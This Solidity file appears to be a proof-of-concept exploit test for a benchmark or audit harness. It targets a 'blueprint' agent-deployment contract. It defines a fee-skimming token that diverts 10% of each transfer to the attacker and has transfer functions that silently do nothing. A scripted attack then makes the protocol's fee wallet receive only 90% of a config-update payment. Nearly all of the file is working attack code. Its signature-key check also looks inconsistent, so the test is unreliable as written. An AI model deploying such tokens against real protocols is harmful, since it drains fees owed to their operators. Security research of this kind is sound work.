// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L04_r1 {
    string public name = "Fee";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public immutable skimTo;
    uint256 public constant FEE_BPS = 1000; // 10%

    constructor(address s) { skimTo = s; }
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address sp, uint256 a) external returns (bool) {
        allowance[msg.sender][sp] = a; return true;
    }
    function safeTransferFrom(address from, address to, uint256 a) external returns (bool) {
        uint256 allow = allowance[from][msg.sender];
        require(allow >= a, "allowance");
        require(balanceOf[from] >= a, "balance");
        allowance[from][msg.sender] = allow - a;
        uint256 fee = a * FEE_BPS / 10000;
        balanceOf[from] -= a;
        balanceOf[to] += a - fee;
        balanceOf[skimTo] += fee;
        return true;
    }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9020_L04_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address relayer = makeAddr("relayer");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup(address feeToken) private {
        blueprint.addPaymentAddress(feeToken);
        blueprint.setCreateAgentTokenCost(feeToken, 0);
        blueprint.setUpdateCreateAgentTokenCost(feeToken, 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _attacker(relayer);
        _protocol(feeWallet);

        vm.startPrank(attacker);
        FeeToken_9020_L04_r1 feeToken = new FeeToken_9020_L04_r1(attacker);
        feeToken.mint(attacker, 1_000_000e18);
        feeToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _setup(address(feeToken));
        _measureToken(address(feeToken));

        // attacker creates an agent (deployment) paid via feeToken path
        vm.startPrank(attacker);
        bytes32 pid = keccak256("proj");
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "prop", address(0), "https://srv", address(feeToken)
        );
        vm.stopPrank();

        // worker picks up the request so config update is allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        uint256 walletBefore = feeToken.balanceOf(feeWallet);

        // attacker signs the update-config digest; relayer submits with fee token
        string memory cfg = "newConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        uint256 pk = 0xA11CE;
        require(vm.addr(pk) == attacker, "key mismatch");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(feeToken), pid, reqId, cfg, sig);

        uint256 received = feeToken.balanceOf(feeWallet) - walletBefore;
        // call succeeded but protocol received only 90% of the 100e18 cost
        assertTrue(received < 100e18, "no fee skim / full amount received");
        assertEq(received, 90e18, "unexpected received amount");
        assertGt(feeToken.balanceOf(attacker), 999_900e18, "attacker did not skim fee");
    }
}
